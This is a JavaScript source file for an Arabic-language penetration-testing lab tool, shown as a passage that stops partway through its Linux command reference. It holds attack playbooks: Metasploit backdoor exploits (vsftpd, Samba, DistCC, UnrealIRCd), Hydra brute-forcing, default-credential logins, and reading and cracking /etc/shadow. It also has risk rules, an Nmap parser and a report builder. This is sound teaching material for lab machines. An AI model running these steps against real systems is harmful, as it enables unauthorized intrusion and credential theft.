/* CyberLab - pure logic (browser + Node, no dependencies).
   Lab playbooks, Nmap XML parsing, service risk rules, report builder.
   For authorized lab targets only (your own machines / course labs). */
(function (global) {
  'use strict';

  /* ---------- attack playbooks, from the course material ----------
     Each playbook matches services by port/name/version and carries
     ordered steps. {IP} in commands is replaced with the machine IP. */
  var PLAYBOOKS = [
    {
      id: 'recon', title: 'استطلاع وفحص (Recon)', always: true,
      match: function () { return true; },
      steps: [
        { title: 'اكتشاف الجهاز والتأكد إنه شغال', cmd: 'ping -c 3 {IP}',
          expect: 'ردود ICMP يعني الجهاز صاحي على الشبكة' },
        { title: 'فحص سريع لأهم البورتات', cmd: 'nmap -F {IP}',
          expect: 'قائمة بالبورتات المفتوحة الشائعة' },
        { title: 'فحص شامل بالإصدارات ونظام التشغيل', cmd: 'nmap -sV -O {IP}',
          expect: 'اسم وإصدار كل خدمة، وده اللي بيحدد الهجوم المناسب' },
        { title: 'حفظ نتيجة الفحص ملف عشان تستوردها هنا', cmd: 'nmap -sV -oX scan.xml {IP}',
          expect: 'ملف scan.xml تستورده في قسم الفحص في CyberLab' },
        { title: 'فحص SYN بـHping لبورت معين', cmd: 'sudo hping3 -S -p 22 -c 3 {IP}',
          expect: 'SA يعني البورت مفتوح، RA يعني مقفول' }
      ]
    },
    {
      id: 'vsftpd', title: 'vsftpd 2.3.4 Backdoor (FTP)',
      match: function (s) { return /vsftpd/i.test(s.version || '') || (s.port === 21 && /2\.3\.4/.test(s.version || '')); },
      steps: [
        { title: 'التأكد من إصدار vsftpd', cmd: 'nmap -sV -p 21 {IP}',
          expect: 'لازم يظهر vsftpd 2.3.4 بالظبط، دي النسخة اللي فيها الباب الخلفي' },
        { title: 'فتح Metasploit', cmd: 'msfconsole', expect: 'تظهر واجهة msf6 >' },
        { title: 'اختيار الـExploit', cmd: 'use exploit/unix/ftp/vsftpd_234_backdoor', expect: '' },
        { title: 'تحديد الهدف', cmd: 'set RHOSTS {IP}', expect: '' },
        { title: 'تشغيل الهجوم', cmd: 'run', expect: 'جلسة Shell مفتوحة على الجهاز' },
        { title: 'التأكد من الصلاحيات', cmd: 'whoami && id', expect: 'root يعني نجحت بأعلى صلاحية' }
      ]
    },
    {
      id: 'samba', title: 'Samba usermap_script (SMB)',
      match: function (s) { return s.port === 139 || s.port === 445 || /samba|netbios|microsoft-ds/i.test((s.service || '') + ' ' + (s.version || '')); },
      steps: [
        { title: 'معرفة إصدار Samba', cmd: 'nmap -sV -p 139,445 {IP}',
          expect: 'Samba 3.0.x هي النسخ المصابة بـusermap_script' },
        { title: 'فتح Metasploit', cmd: 'msfconsole', expect: '' },
        { title: 'اختيار الـExploit', cmd: 'use exploit/multi/samba/usermap_script', expect: '' },
        { title: 'تحديد الهدف', cmd: 'set RHOSTS {IP}', expect: '' },
        { title: 'تشغيل الهجوم', cmd: 'run', expect: 'جلسة على الجهاز بصلاحيات root غالبًا' },
        { title: 'التأكد من الصلاحيات', cmd: 'whoami && id', expect: 'root' }
      ]
    },
    {
      id: 'ssh-hydra', title: 'Hydra على SSH (كلمات مرور ضعيفة)',
      match: function (s) { return s.port === 22 || /ssh/i.test(s.service || ''); },
      steps: [
        { title: 'اعمل ملف اليوزرز بنفسك', cmd: 'nano users.txt',
          expect: 'اكتب يوزر في كل سطر، واحفظ بـCtrl+O وبعدين Ctrl+X' },
        { title: 'اعمل ملف كلمات المرور بنفسك', cmd: 'nano passwords.txt',
          expect: 'كلمة مرور في كل سطر' },
        { title: 'هجوم Hydra على SSH', cmd: 'hydra -L users.txt -P passwords.txt ssh://{IP}',
          expect: 'سطر فيه login وpassword يعني لقيت بيانات دخول صح' },
        { title: 'الدخول بالبيانات اللي لقيتها', cmd: 'ssh USER@{IP}',
          expect: 'استبدل USER باليوزر اللي ظهر في نتيجة Hydra' }
      ]
    },
    {
      id: 'ftp-hydra', title: 'Hydra على FTP',
      match: function (s) { return s.port === 21 || /^ftp/i.test(s.service || ''); },
      steps: [
        { title: 'تجربة دخول Anonymous الأول', cmd: 'ftp {IP}',
          expect: 'جرّب يوزر anonymous وباسورد فاضي أو أي إيميل' },
        { title: 'هجوم Hydra على FTP', cmd: 'hydra -L users.txt -P passwords.txt ftp://{IP}',
          expect: 'بيانات دخول صح لو ظهرت في النتيجة' }
      ]
    },
    {
      id: 'mysql', title: 'MySQL ببيانات ضعيفة',
      match: function (s) { return s.port === 3306 || /mysql/i.test(s.service || ''); },
      steps: [
        { title: 'تجربة دخول root من غير باسورد', cmd: 'mysql -h {IP} -u root',
          expect: 'لو دخلت على طول فدي ثغرة إعدادات خطيرة' },
        { title: 'أو من Metasploit', cmd: 'use auxiliary/scanner/mysql/mysql_login', expect: '' },
        { title: 'تحديد الهدف وتشغيل الفحص', cmd: 'set RHOSTS {IP}\nrun',
          expect: 'نتيجة فيها بيانات دخول ناجحة' }
      ]
    },
    {
      id: 'postgres', title: 'PostgreSQL ببيانات ضعيفة',
      match: function (s) { return s.port === 5432 || /postgres/i.test(s.service || ''); },
      steps: [
        { title: 'فحص بيانات الدخول من Metasploit', cmd: 'use auxiliary/scanner/postgres/postgres_login', expect: '' },
        { title: 'تحديد الهدف وتشغيل الفحص', cmd: 'set RHOSTS {IP}\nrun', expect: '' }
      ]
    },
    {
      id: 'tomcat', title: 'Tomcat Manager',
      match: function (s) { return /tomcat/i.test(s.version || '') || s.port === 8180; },
      steps: [
        { title: 'فتح صفحة المدير في المتصفح', cmd: 'http://{IP}:8180/manager/html',
          expect: 'صفحة تسجيل دخول المدير' },
        { title: 'تجربة بيانات افتراضية', cmd: 'tomcat / tomcat',
          expect: 'أشهر بيانات افتراضية، جرّب كمان admin/admin' },
        { title: 'أو فحص من Metasploit', cmd: 'use auxiliary/scanner/http/tomcat_mgr_login', expect: '' },
        { title: 'تحديد الهدف والتشغيل', cmd: 'set RHOSTS {IP}\nset RPORT 8180\nrun', expect: '' }
      ]
    },
    {
      id: 'distcc', title: 'DistCC RCE',
      match: function (s) { return s.port === 3632 || /distcc/i.test((s.service || '') + ' ' + (s.version || '')); },
      steps: [
        { title: 'فتح Metasploit', cmd: 'msfconsole', expect: '' },
        { title: 'اختيار الـExploit', cmd: 'use exploit/unix/misc/distcc_exec', expect: '' },
        { title: 'تحديد الهدف والتشغيل', cmd: 'set RHOSTS {IP}\nrun', expect: 'جلسة Shell' }
      ]
    },
    {
      id: 'unrealircd', title: 'UnrealIRCd Backdoor',
      match: function (s) { return /unreal/i.test(s.version || '') || s.port === 6667; },
      steps: [
        { title: 'فتح Metasploit', cmd: 'msfconsole', expect: '' },
        { title: 'اختيار الـExploit', cmd: 'use exploit/unix/irc/unreal_ircd_3281_backdoor', expect: '' },
        { title: 'تحديد الهدف والتشغيل', cmd: 'set RHOSTS {IP}\nrun', expect: 'جلسة Shell' }
      ]
    },
    {
      id: 'vnc', title: 'VNC بباسورد ضعيف',
      match: function (s) { return s.port === 5900 || /vnc/i.test(s.service || ''); },
      steps: [
        { title: 'فحص باسورد VNC من Metasploit', cmd: 'use auxiliary/scanner/vnc/vnc_login', expect: '' },
        { title: 'تحديد الهدف والتشغيل', cmd: 'set RHOSTS {IP}\nrun',
          expect: 'على Metasploitable الباسورد المشهور هو password' }
      ]
    },
    {
      id: 'post', title: 'ما بعد الاختراق (Post-Exploitation)', always: true,
      match: function () { return true; },
      steps: [
        { title: 'أنا مين وصلاحياتي إيه', cmd: 'whoami && id && hostname', expect: '' },
        { title: 'معلومات النظام', cmd: 'uname -a && cat /etc/os-release', expect: '' },
        { title: 'اليوزرز على الجهاز', cmd: 'cat /etc/passwd', expect: '' },
        { title: 'ملف الهاشات (محتاج root)', cmd: 'cat /etc/shadow',
          expect: 'انسخ سطر اليوزر عشان تكسره بـJohn' },
        { title: 'كسر الهاش بـJohn', cmd: 'john --wordlist=passwords.txt hash.txt',
          expect: 'اعمل hash.txt بنفسك بـnano وحط فيه سطر الهاش' },
        { title: 'عرض النتيجة', cmd: 'john --show hash.txt', expect: 'الباسورد ظاهر جنب اليوزر' }
      ]
    }
  ];

  function playbooksFor(services) {
    var list = services || [];
    return PLAYBOOKS.filter(function (p) {
      if (p.always) return true;
      return list.some(function (s) { return p.match(s); });
    });
  }

  function fillIp(cmd, ip) {
    return String(cmd || '').split('{IP}').join(ip || 'TARGET_IP');
  }

  /* ---------- service risk rules ---------- */
  var RISK_RULES = [
    { test: function (s) { return /vsftpd 2\.3\.4/i.test(s.version || ''); },
      level: 'critical', why: 'vsftpd 2.3.4 فيها باب خلفي معروف بيدي root على طول' },
    { test: function (s) { return s.port === 23 || /telnet/i.test(s.service || ''); },
      level: 'critical', why: 'Telnet بيبعت كل حاجة من غير تشفير، بما فيها الباسوردات' },
    { test: function (s) { return s.port === 21 || /^ftp/i.test(s.service || ''); },
      level: 'high', why: 'FTP من غير تشفير، وغالبًا بيقبل دخول Anonymous أو باسوردات ضعيفة' },
    { test: function (s) { return (s.port === 139 || s.port === 445) && /samba.*3\.0/i.test(s.version || ''); },
      level: 'critical', why: 'Samba 3.0.x مصابة بثغرة usermap_script اللي بتدي root' },
    { test: function (s) { return s.port === 139 || s.port === 445; },
      level: 'medium', why: 'SMB مفتوح: مشاركات ملفات ومعلومات عن الجهاز، ولازم يتقفل من بره الشبكة' },
    { test: function (s) { return s.port === 3306 || /mysql/i.test(s.service || ''); },
      level: 'high', why: 'MySQL مكشوف على الشبكة، وغالبًا root من غير باسورد أو بباسورد ضعيف' },
    { test: function (s) { return s.port === 5432 || /postgres/i.test(s.service || ''); },
      level: 'high', why: 'PostgreSQL مكشوف على الشبكة وبياناته الافتراضية ضعيفة' },
    { test: function (s) { return s.port === 5900 || /vnc/i.test(s.service || ''); },
      level: 'high', why: 'VNC بيدي تحكم كامل في الشاشة، وباسورده غالبًا ضعيف' },
    { test: function (s) { return s.port === 3632 || /distcc/i.test(s.service || ''); },
      level: 'critical', why: 'DistCC بيقبل أوامر تنفيذ عن بعد من غير تحقق كفاية' },
    { test: function (s) { return /unreal/i.test(s.version || ''); },
      level: 'critical', why: 'UnrealIRCd المصابة فيها باب خلفي معروف' },
    { test: function (s) { return s.port === 8180 || /tomcat/i.test(s.version || ''); },
      level: 'medium', why: 'Tomcat Manager ببيانات افتراضية ممكن يرفع ملفات وينفذ كود' },
    { test: function (s) { return s.port === 22 || /ssh/i.test(s.service || ''); },
      level: 'low', why: 'SSH آمن نسبيًا، الخطر بس لو الباسوردات ضعيفة وقابلة للتخمين' },
    { test: function (s) { return s.port === 80 || /^http/i.test(s.service || ''); },
      level: 'low', why: 'HTTP من غير تشفير، شوف إصدار السيرفر والصفحات المتاحة' }
  ];
  var RISK_ORDER = { critical: 0, high: 1, medium: 2, low: 3, info: 4 };

  function assessService(service) {
    for (var i = 0; i < RISK_RULES.length; i++) {
      if (RISK_RULES[i].test(service)) {
        return { level: RISK_RULES[i].level, why: RISK_RULES[i].why };
      }
    }
    return { level: 'info', why: 'خدمة مفتوحة، راجع إصدارها وإعداداتها' };
  }
  function assessServices(services) {
    return (services || []).map(function (s) {
      var a = assessService(s);
      return { port: s.port, protocol: s.protocol || 'tcp', service: s.service || '',
        version: s.version || '', level: a.level, why: a.why };
    }).sort(function (a, b) {
      return RISK_ORDER[a.level] - RISK_ORDER[b.level] || a.port - b.port;
    });
  }
  function riskScore(services) {
    var weights = { critical: 40, high: 20, medium: 10, low: 3, info: 1 };
    var score = assessServices(services).reduce(function (sum, s) {
      return sum + (weights[s.level] || 0);
    }, 0);
    return Math.min(100, score);
  }

  /* ---------- Nmap XML parsing (regex based, no DOM needed) ---------- */
  function attr(tag, name) {
    var m = new RegExp(name + '="([^"]*)"').exec(tag || '');
    return m ? m[1] : '';
  }
  function decodeXml(s) {
    return String(s || '')
      .replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&quot;/g, '"')
      .replace(/&apos;/g, "'").replace(/&amp;/g, '&');
  }
  function parseNmapXml(xml) {
    var text = String(xml || '');
    if (text.length > 10000000) {
      return { ok: false, error: 'xml-too-large', hosts: [] };
    }
    if (text.indexOf('<nmaprun') === -1 && text.indexOf('<host') === -1) {
      return { ok: false, error: 'not-nmap-xml', hosts: [] };
    }
    var hosts = [];
    var hostBlocks = text.split(/<host[\s>]/).slice(1, 1025);
    hostBlocks.forEach(function (block) {
      var statusTag = (/<status[^>]*>/.exec(block) || [''])[0];
      if (/state="down"/.test(statusTag)) return;
      var ip = '';
      var addrRe = /<address[^>]*>/g, addrTag;
      while ((addrTag = addrRe.exec(block)) !== null) {
        if (/addrtype="ipv4"/.test(addrTag[0]) || !ip) ip = attr(addrTag[0], 'addr');
      }
      if (!ip) return;
      var hostname = decodeXml(attr((/<hostname\s[^>]*>/.exec(block) || [''])[0], 'name'));
      var os = decodeXml(attr((/<osmatch[^>]*>/.exec(block) || [''])[0], 'name'));
      var services = [];
      var portRe = /<port\s[^>]*>([\s\S]*?)<\/port>/g, portMatch;
      while ((portMatch = portRe.exec(block)) !== null) {
        var openTag = portMatch[0].slice(0, portMatch[0].indexOf('>') + 1);
        var inner = portMatch[1];
        var stateTag = (/<state[^>]*>/.exec(inner) || [''])[0];
        if (!/state="open"/.test(stateTag)) continue;
        var serviceTag = (/<service[^>]*>/.exec(inner) || [''])[0];
        var version = [attr(serviceTag, 'product'), attr(serviceTag, 'version'),
          attr(serviceTag, 'extrainfo')].filter(Boolean).join(' ');
        services.push({
          port: Number(attr(openTag, 'portid')) || 0,
          protocol: attr(openTag, 'protocol') || 'tcp',
          service: decodeXml(attr(serviceTag, 'name')),
          version: decodeXml(version)
        });
      }
      hosts.push({ ip: String(ip).slice(0, 64),
        hostname: hostname.slice(0, 253), os: os.slice(0, 200),
        services: services.slice(0, 256).map(function (svc) {
          return { port: Math.min(65535, Math.max(0, svc.port)),
            protocol: String(svc.protocol || 'tcp').slice(0, 16),
            service: String(svc.service || '').slice(0, 100),
            version: String(svc.version || '').slice(0, 300) };
        }) });
    });
    return { ok: hosts.length > 0, error: hosts.length ? null : 'no-hosts', hosts: hosts };
  }

  /* ---------- progress + report ---------- */
  function machineProgress(machine) {
    var steps = (machine && machine.steps) || [];
    var done = steps.filter(function (s) { return s.done; }).length;
    return { done: done, total: steps.length,
      percent: steps.length ? Math.round((done / steps.length) * 100) : 0 };
  }

  function buildReport(machine, author, dateStr) {
    var lines = [];
    lines.push('# تقرير لاب: ' + machine.name);
    lines.push('');
    lines.push('- **الهدف (IP):** `' + machine.ip + '`');
    if (machine.os) lines.push('- **نظام التشغيل:** ' + machine.os);
    if (machine.difficulty) lines.push('- **المستوى:** ' + machine.difficulty);
    if (author) lines.push('- **إعداد:** ' + author);
    if (dateStr) lines.push('- **التاريخ:** ' + dateStr);
    var prog = machineProgress(machine);
    lines.push('- **التقدم:** ' + prog.done + '/' + prog.total + ' خطوة (' + prog.percent + '%)');
    lines.push('');
    lines.push('> تقرير تعليمي على ماشين لاب مصرح بيها (جهازي / لاب الكلية).');
    lines.push('');
    if ((machine.services || []).length) {
      lines.push('## الخدمات المكتشفة');
      lines.push('');
      lines.push('| البورت | الخدمة | الإصدار | الخطورة | السبب |');
      lines.push('|---|---|---|---|---|');
      assessServices(machine.services).forEach(function (s) {
        lines.push('| ' + s.port + '/' + s.protocol + ' | ' + (s.service || '-') +
          ' | ' + (s.version || '-') + ' | ' + s.level + ' | ' + s.why + ' |');
      });
      lines.push('');
    }
    lines.push('## خطوات الهجوم');
    lines.push('');
    var currentPlaybook = null;
    (machine.steps || []).forEach(function (step, i) {
      if (step.playbook && step.playbook !== currentPlaybook) {
        currentPlaybook = step.playbook;
        lines.push('### ' + currentPlaybook);
        lines.push('');
      }
      lines.push((i + 1) + '. ' + (step.done ? '✅' : '⬜') + ' **' + step.title + '**');
      if (step.cmd) {
        lines.push('');
        lines.push('   ```bash');
        fillIp(step.cmd, machine.ip).split('\n').forEach(function (l) {
          lines.push('   ' + l);
        });
        lines.push('   ```');
      }
      if (step.expect) lines.push('   - النتيجة المتوقعة: ' + step.expect);
      if (step.note) lines.push('   - ملاحظة: ' + step.note);
      lines.push('');
    });
    if (machine.notes) {
      lines.push('## ملاحظات');
      lines.push('');
      lines.push(machine.notes);
      lines.push('');
    }
    lines.push('## الدفاع والوقاية');
    lines.push('');
    lines.push('- حدّث الخدمات القديمة واقفل أي بورت مش محتاجه.');
    lines.push('- استخدم كلمات مرور قوية وعطّل الدخول الافتراضي وAnonymous.');
    lines.push('- شغّل الخدمات المشفرة بس (SSH/HTTPS بدل Telnet/FTP/HTTP).');
    lines.push('- راجع صلاحيات المشاركات وقواعد البيانات وما تعرضهاش على الشبكة.');
    lines.push('');
    return lines.join('\n');
  }

  /* ---------- Linux machine: every command you might need ----------
     Sections of commands with Arabic explanations. Used as a ready
     machine in the lab and merged into the commands library. */
  var LINUX_SECTIONS = [
    { title: '🧭 التنقل والملفات', steps: [
      ['أنا فين دلوقت', 'pwd', 'المسار الكامل للمجلد الحالي'],
      ['عرض ملفات المجلد', 'ls -la', 'كل الملفات بما فيها المخفية، بالتفاصيل'],
      ['عرض مرتب بالأحدث', 'ls -lt', 'الأحدث فوق'],
      ['عرض بأحجام مقروءة', 'ls -lh', 'KB وMB بدل البايت'],
      ['دخول مجلد', 'cd /path/to/folder', 'غيّر المسار حسب مكانك'],
      ['رجوع خطوة لورا', 'cd ..', 'المجلد اللي فوق'],
      ['الرجوع للبيت', 'cd ~', 'مجلد المستخدم بتاعك'],
      ['الرجوع للمكان اللي فات', 'cd -', 'آخر مجلد كنت فيه'],
      ['إنشاء مجلد', 'mkdir folder', ''],
      ['إنشاء مجلدات متداخلة', 'mkdir -p a/b/c', 'بيعمل كل المستويات مرة واحدة'],
      ['إنشاء ملف فاضي', 'touch file.txt', 'أو تحديث وقت تعديله لو موجود'],
      ['نسخ ملف', 'cp file.txt copy.txt', ''],
      ['نسخ مجلد كامل', 'cp -r folder folder2', '-r يعني بكل اللي جواه'],
      ['نقل أو إعادة تسمية', 'mv old.txt new.txt', 'نفس الأمر للنقل والتسمية'],
      ['حذف ملف', 'rm file.txt', 'مفيش سلة مهملات، خلي بالك'],
      ['حذف مجلد بكل اللي فيه', 'rm -rf folder', 'خطير: بيمسح من غير ما يسأل'],
      ['شجرة المجلدات', 'tree -L 2', 'عرض مرئي لمستويين'],
      ['نوع الملف الحقيقي', 'file file.txt', 'بيقولك نوعه من محتواه مش اسمه'],
      ['حجم مجلد', 'du -sh folder', 'الحجم الكلي بشكل مقروء'],
      ['لينك رمزي', 'ln -s /path/target linkname', 'اختصار لملف أو مجلد']
    ]},
    { title: '📄 عرض وتحرير النصوص', steps: [
      ['عرض ملف كامل', 'cat file.txt', 'للملفات الصغيرة'],
      ['عرض بأرقام أسطر', 'cat -n file.txt', ''],
      ['تصفح ملف طويل', 'less file.txt', 'q للخروج، / للبحث جواه'],
      ['أول 20 سطر', 'head -n 20 file.txt', ''],
      ['آخر 20 سطر', 'tail -n 20 file.txt', ''],
      ['متابعة ملف لايف', 'tail -f /var/log/syslog', 'مفيد مع اللوجز، Ctrl+C للوقف'],
      ['تحرير بـnano', 'nano file.txt', 'Ctrl+O حفظ، Ctrl+X خروج'],
      ['تحرير بـvim', 'vim file.txt', 'i للكتابة، Esc وبعدين :wq حفظ وخروج'],
      ['عدد الأسطر والكلمات', 'wc -l file.txt', '-l أسطر، -w كلمات، -c حروف'],
      ['كتابة نص في ملف', 'echo "hello" > file.txt', '> بيكتب من الأول ويمسح القديم'],
      ['إضافة سطر لملف', 'echo "more" >> file.txt', '>> بيضيف في الآخر'],
      ['مقارنة ملفين', 'diff file1.txt file2.txt', 'بيوريك الفروق سطر بسطر']
    ]},
    { title: '🔍 البحث', steps: [
      ['البحث عن ملف بالاسم', 'find /home -name "*.txt"', 'ابحث في /home عن ملفات txt'],
      ['ملفات اتعدلت النهاردة', 'find . -mtime -1', 'آخر 24 ساعة'],
      ['ملفات كبيرة', 'find / -size +100M 2>/dev/null', 'أكبر من 100 ميجا'],
      ['بحث جوه الملفات', 'grep -r "password" .', 'كل الملفات اللي فيها الكلمة'],
      ['بحث من غير حساسية حروف', 'grep -ri "error" /var/log', ''],
      ['بحث برقم السطر', 'grep -n "root" /etc/passwd', ''],
      ['مكان برنامج', 'which nmap', 'المسار الكامل للأمر'],
      ['أماكن ملفات برنامج', 'whereis python3', ''],
      ['بحث سريع في قاعدة البيانات', 'locate file.txt', 'أسرع من find بس محتاج updatedb'],
      ['تحديث قاعدة locate', 'sudo updatedb', '']
    ]},
    { title: '🔐 الصلاحيات والملكية', steps: [
      ['عرض الصلاحيات', 'ls -l file.txt', 'r قراءة، w كتابة، x تنفيذ'],
      ['إعطاء صلاحية تنفيذ', 'chmod +x script.sh', 'عشان تشغّل سكربت'],
      ['صلاحيات بالأرقام', 'chmod 755 file', '7=كل حاجة، 5=قراءة وتنفيذ، 4=قراءة بس'],
      ['صلاحيات خاصة بالمالك بس', 'chmod 600 file', 'للملفات الحساسة زي مفاتيح SSH'],
      ['تغيير المالك', 'sudo chown user:group file', ''],
      ['تغيير مالك مجلد كامل', 'sudo chown -R user folder', ''],
      ['تشغيل كـroot', 'sudo command', 'صلاحيات المدير لأمر واحد'],
      ['دخول كـroot', 'sudo -i', 'جلسة كاملة كمدير، خلي بالك'],
      ['أنا أقدر أعمل إيه بـsudo', 'sudo -l', 'الأوامر المسموحة ليك'],
      ['ملفات بصلاحية SUID', 'find / -perm -4000 2>/dev/null', 'مهم في فحص الأمان ورفع الصلاحيات']
    ]},
    { title: '👥 المستخدمين والمجموعات', steps: [
      ['أنا مين', 'whoami', ''],
      ['تفاصيل المستخدم', 'id', 'الـUID والمجموعات'],
      ['مين داخل دلوقت', 'who', 'الجلسات الحالية'],
      ['آخر دخولات', 'last', 'تاريخ تسجيل الدخول'],
      ['كل المستخدمين', 'cat /etc/passwd', 'حسابات النظام'],
      ['المجموعات', 'cat /etc/group', ''],
      ['إضافة مستخدم', 'sudo adduser newuser', 'بيعمل مجلد بيت وكلمة مرور'],
      ['حذف مستخدم', 'sudo deluser newuser', ''],
      ['تغيير كلمة مرور', 'passwd', 'كلمتك انت، أو sudo passwd user لغيرك'],
      ['إضافة مستخدم لمجموعة', 'sudo usermod -aG sudo user', 'مثال: مجموعة sudo'],
      ['مجموعات مستخدم', 'groups user', '']
    ]},
    { title: '⚙️ العمليات والخدمات', steps: [
      ['كل العمليات', 'ps aux', 'كل اللي شغال على الجهاز'],
      ['عملياتي أنا', 'ps -u $USER', ''],
      ['مراقبة لايف', 'top', 'q للخروج'],
      ['مراقبة أجمل', 'htop', 'لو متثبت'],
      ['قتل عملية برقمها', 'kill PID', 'غيّر PID برقم العملية'],
      ['قتل بالقوة', 'kill -9 PID', 'آخر حل'],
      ['قتل بالاسم', 'pkill firefox', ''],
      ['تشغيل في الخلفية', 'command &', 'ويرجعلك التيرمينال'],
      ['مهام الخلفية', 'jobs', ''],
      ['رجوع مهمة للمقدمة', 'fg', ''],
      ['حالة خدمة', 'systemctl status ssh', 'غيّر اسم الخدمة'],
      ['تشغيل خدمة', 'sudo systemctl start ssh', ''],
      ['إيقاف خدمة', 'sudo systemctl stop ssh', ''],
      ['إعادة تشغيل خدمة', 'sudo systemctl restart ssh', ''],
      ['تشغيل تلقائي مع الإقلاع', 'sudo systemctl enable ssh', ''],
      ['لوجز خدمة', 'journalctl -u ssh -f', 'متابعة لايف']
    ]},
    { title: '🌐 الشبكة', steps: [
      ['عنوان IP بتاعي', 'ip a', 'كل كروت الشبكة وعناوينها'],
      ['IP بشكل مختصر', 'hostname -I', ''],
      ['جدول التوجيه', 'ip route', 'البوابة الافتراضية'],
      ['بينج جهاز', 'ping -c 4 8.8.8.8', 'النت واصل؟'],
      ['بينج اسم موقع', 'ping -c 4 google.com', 'بيختبر DNS كمان'],
      ['ترجمة اسم لعنوان', 'nslookup google.com', 'أو dig google.com'],
      ['البورتات المستمعة', 'ss -tulpn', 'مين فاتح بورتات على الجهاز'],
      ['الاتصالات الحالية', 'ss -tunap', ''],
      ['تنزيل ملف', 'wget https://example.com/file.zip', ''],
      ['جلب محتوى رابط', 'curl https://example.com', ''],
      ['حفظ رابط في ملف', 'curl -o file.html https://example.com', ''],
      ['هيدرز بس', 'curl -I https://example.com', 'حالة السيرفر ونوعه'],
      ['مسار الحزم لموقع', 'traceroute google.com', ''],
      ['جدول ARP', 'ip neigh', 'الأجهزة المعروفة على الشبكة المحلية'],
      ['إعدادات DNS', 'cat /etc/resolv.conf', ''],
      ['اسم الجهاز', 'hostname', '']
    ]},
    { title: '📦 الحزم والتحديثات', steps: [
      ['تحديث قائمة الحزم', 'sudo apt update', 'أول خطوة دايمًا في ديبيان/أوبونتو'],
      ['ترقية النظام', 'sudo apt upgrade -y', ''],
      ['تثبيت برنامج', 'sudo apt install nmap -y', 'غيّر اسم البرنامج'],
      ['حذف برنامج', 'sudo apt remove nmap', ''],
      ['حذف مع الإعدادات', 'sudo apt purge nmap', ''],
      ['تنظيف الحزم الزايدة', 'sudo apt autoremove', ''],
      ['بحث عن حزمة', 'apt search keyword', ''],
      ['معلومات حزمة', 'apt show nmap', ''],
      ['حزم متثبتة', 'dpkg -l | grep nmap', ''],
      ['تثبيت ملف deb', 'sudo dpkg -i file.deb', 'وبعدها sudo apt install -f لو في نقص']
    ]},
    { title: '💾 الأقراص والمساحة', steps: [
      ['مساحة الأقراص', 'df -h', 'المستخدم والفاضي لكل قسم'],
      ['أكبر مجلدات هنا', 'du -h --max-depth=1 . | sort -h', 'مين واكل المساحة'],
      ['الأقراص والأقسام', 'lsblk', 'شجرة الأقراص'],
      ['تفاصيل الأقراص', 'sudo fdisk -l', ''],
      ['تركيب قسم', 'sudo mount /dev/sdb1 /mnt', ''],
      ['فك تركيب', 'sudo umount /mnt', ''],
      ['الرام والسواب', 'free -h', 'الذاكرة المستخدمة والفاضية'],
      ['معلومات المعالج', 'lscpu', ''],
      ['أجهزة USB', 'lsusb', ''],
      ['أجهزة PCI', 'lspci', '']
    ]},
    { title: '🗜️ الضغط والأرشفة', steps: [
      ['ضغط مجلد tar.gz', 'tar -czvf archive.tar.gz folder', ''],
      ['فك tar.gz', 'tar -xzvf archive.tar.gz', ''],
      ['عرض محتويات أرشيف', 'tar -tzvf archive.tar.gz', 'من غير فك'],
      ['ضغط zip', 'zip -r archive.zip folder', ''],
      ['فك zip', 'unzip archive.zip', ''],
      ['ضغط ملف واحد', 'gzip file.txt', 'بيبقى file.txt.gz'],
      ['فك gzip', 'gunzip file.txt.gz', '']
    ]},
    { title: '✂️ فلترة النصوص', steps: [
      ['استخراج عمود', "awk '{print $1}' file.txt", 'أول عمود من كل سطر'],
      ['استبعاد أسطر', 'grep -v "pattern" file.txt', 'كل الأسطر ما عدا اللي فيها الكلمة'],
      ['عدّ الأسطر المطابقة', 'grep -c "error" log.txt', ''],
      ['استبدال نص', "sed 's/old/new/g' file.txt", 'بيعرض النتيجة، ضيف -i للحفظ في الملف'],
      ['ترتيب أسطر', 'sort file.txt', ''],
      ['ترتيب رقمي', 'sort -n numbers.txt', ''],
      ['إزالة المكرر', 'sort file.txt | uniq', 'لازم ترتيب الأول'],
      ['عدّ التكرارات', 'sort file.txt | uniq -c | sort -nr', 'الأكثر تكرارًا فوق'],
      ['قص أعمدة بفاصل', 'cut -d: -f1 /etc/passwd', 'أسماء المستخدمين بس'],
      ['تحويل حروف صغيرة لكبيرة', "tr 'a-z' 'A-Z' < file.txt", ''],
      ['دمج أوامر ببايب', 'ps aux | grep ssh', '| بيبعت ناتج أمر للي بعده']
    ]},
    { title: '🐚 الشل والمتغيرات', steps: [
      ['عرض متغير', 'echo $HOME', 'أو $USER و$PATH'],
      ['كل متغيرات البيئة', 'env', ''],
      ['تعريف متغير', 'name="ibrahim"', 'من غير مسافات حوالين ='],
      ['استخدام متغير', 'echo $name', ''],
      ['اختصار لأمر', 'alias ll="ls -la"', 'حطه في ~/.bashrc عشان يثبت'],
      ['تاريخ الأوامر', 'history', ''],
      ['تكرار آخر أمر بـsudo', 'sudo !!', ''],
      ['إعادة تحميل إعدادات الشل', 'source ~/.bashrc', 'بعد تعديل .bashrc'],
      ['مسح الشاشة', 'clear', 'أو Ctrl+L'],
      ['مساعدة أمر', 'man ls', 'الدليل الكامل، q للخروج'],
      ['مساعدة مختصرة', 'ls --help', ''],
      ['تشغيل سكربت', 'bash script.sh', 'أو ./script.sh بعد chmod +x'],
      ['جدولة مهام', 'crontab -e', 'مهام دورية تلقائية'],
      ['عرض مهام مجدولة', 'crontab -l', '']
    ]},
    { title: '🔑 SSH ونقل الملفات', steps: [
      ['دخول جهاز تاني', 'ssh user@192.168.1.10', 'غيّر اليوزر والعنوان'],
      ['دخول ببورت مختلف', 'ssh -p 2222 user@host', ''],
      ['نسخ ملف لجهاز تاني', 'scp file.txt user@host:/home/user/', ''],
      ['جلب ملف من جهاز تاني', 'scp user@host:/path/file.txt .', 'النقطة يعني هنا'],
      ['مزامنة مجلد', 'rsync -av folder/ user@host:/backup/', 'بينقل المتغير بس'],
      ['عمل مفتاح SSH', 'ssh-keygen -t ed25519', 'زوج مفاتيح للدخول من غير كلمة مرور'],
      ['نسخ مفتاحك للسيرفر', 'ssh-copy-id user@host', 'بعدها الدخول بالمفتاح'],
      ['نفق بورت', 'ssh -L 8080:localhost:80 user@host', 'بورت محلي يوصل لخدمة بعيدة']
    ]},
    { title: '🖥️ معلومات النظام', steps: [
      ['إصدار الكيرنل', 'uname -r', ''],
      ['كل معلومات النظام', 'uname -a', ''],
      ['توزيعة لينكس', 'cat /etc/os-release', 'الاسم والإصدار'],
      ['الجهاز شغال من إمتى', 'uptime', 'ومتوسط الحمل'],
      ['التاريخ والوقت', 'date', ''],
      ['تقويم الشهر', 'cal', ''],
